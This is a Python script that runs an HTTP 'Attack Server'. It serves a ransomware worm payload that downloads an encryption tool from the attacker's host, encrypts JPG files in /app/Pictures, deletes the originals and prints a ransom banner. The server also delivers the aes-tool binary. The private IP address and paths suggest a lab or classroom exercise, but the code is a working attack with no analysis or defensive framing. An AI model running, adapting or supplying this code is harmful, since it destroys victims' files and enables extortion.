#!/usr/bin/env python3
import http.server, socketserver, sys, os

WORM_CODE_TEMPLATE = r"""
import os, glob, subprocess, urllib.request

ATTACKER_URL = "http://172.18.0.2:{PORT}/aes-tool"
AES_TOOL = "/tmp/aes-tool"

key = os.getenv('AES_KEY')
iv = os.getenv('AES_IV')

print(f"[Worm] Downloading aes-tool from {ATTACKER_URL}...")

try:
    urllib.request.urlretrieve(ATTACKER_URL, AES_TOOL)
    os.chmod(AES_TOOL, 0o755) 
except Exception as e:
    print(f"[Worm] Failed to download tool: {e}")
    exit(1)

print(r'''
                                                            ;i.
                                                             M$L                    .;i.
                                                             M$Y;                .;iii;;.
                                                            ;$YY$i._           .iiii;;;;;
                                                           .iiiYYYYYYiiiii;;;;i;iii;; ;;;
    _____ _                                               .;iYYYYYYiiiiiiYYYiiiiiii;;  ;;;
   / ____(_)                                           .YYYY$$$$YYYYYYYYYYYYYYYYiii;; ;;;;
  | |  __ ___   _____   _ __ ___   ___               .YYY$$$$$$YYYYYY$$$$iiiY$$$$$$$ii;;;;
  | | |_ | \ \ / / _ \ | '_ ` _ \ / _ \             :YYYF`,  TYYYYY$$$$$YYYYYYYi$$$$$iiiii;
  | |__| | |\ V /  __/ | | | | | |  __/             Y$MM: \  :YYYY$$P"````"T$YYMMMMMMMMiiYY.
   \_____|_| \_/ \___| |_| |_| |_|\___|          `.;$$M$$b.,dYY$$Yi; .(     .YYMMM$$$MMMMYY
  |  __ \                                      .._$MMMMM$!YYYYYYYYYi;.`"  .;iiMMM$MMMMMMMYY
  | |__) |__ _ _ __  ___  ___  _ __ ___         ._$MMMP` ```""4$$$$$iiiiiiii$MMMMMMMMMMMMMY;
  |  _  // _` | '_ \/ __|/ _ \| '_ ` _ \         MMMM$:       :$$$$$$$MMMMMMMMMMM$$MMMMMMMYYL
  | | \ \ (_| | | | \__ \ (_) | | | | | |      :MMMM$$.    .;PPb$$$$MMMMMMMMMM$$$$MMMMMMiYYU:
  |_|  \_\__,_|_| |_|___/\___/|_| |_| |_|       iMM$$;;: ;;;;i$$$$$$$MMMMM$$$$MMMMMMMMMMYYYYY
                                                 `$$$$i .. ``:iiii!*\`.$$$$$$$$$MMMMMMM$YiYYY
                                                 :Y$$iii;;;.. ` ..;;i$$$$$$$$$MMMMMM$$YYYYiYY:
                                                  :$$$$$iiiiiii$$$$$$$$$$$MMMMMMMMMMYYYYiiYYYY.
                                                   `$$$$$$$$$$$$$$$$$$$$MMMMMMMM$YYYYYiiiYYYYYY
                                                    YY$$$$$$$$$$$$$$$$MMMMMMM$$YYYiiiiiiYYYYYYY
                                                   :YYYYYY$$$$$$$$$$$$$$$$$$YYYYYYYiiiiYYYYYYi'
''')

for f in glob.glob("/app/Pictures/*.jpg"):
    try:
        subprocess.run([
            AES_TOOL, "enc", key, iv, f, f + ".enc"
        ], check=True)
        os.remove(f)
    except Exception as e:
        print(f"[Worm] Failed to encrypt {f}: {e}")

if os.path.exists(AES_TOOL):
    os.remove(AES_TOOL)
"""

class AttackHandler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/worm':
            # 1. 獲取目前伺服器實際監聽的 Port
            current_port = self.server.server_address[1]
            
            # 2. 動態將 Port 填入 Worm 範本中
            final_worm_code = WORM_CODE_TEMPLATE.replace("{PORT}", str(current_port))
            
            self.send_response(200)
            self.send_header('Content-type', 'text/x-python')
            self.end_headers()
            self.wfile.write(final_worm_code.encode())
            
        elif self.path == '/aes-tool':
            # 讓受害者下載當前目錄下的 aes-tool
            if os.path.exists("aes-tool"):
                self.send_response(200)
                self.send_header('Content-Type', 'application/octet-stream')
                self.end_headers()
                with open("aes-tool", "rb") as f:
                    self.wfile.write(f.read())
            else:
                self.send_error(404, "File Not Found (Make sure aes-tool is compiled and deployed)")
        else:
            super().do_GET()

if __name__ == "__main__":
    # 支援從參數傳入 Port，若無則預設 8888
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8888
    socketserver.TCPServer.allow_reuse_address = True
    with socketserver.TCPServer(("", port), AttackHandler) as httpd:
        print(f"[*] Attack Server on {port}")
        httpd.serve_forever()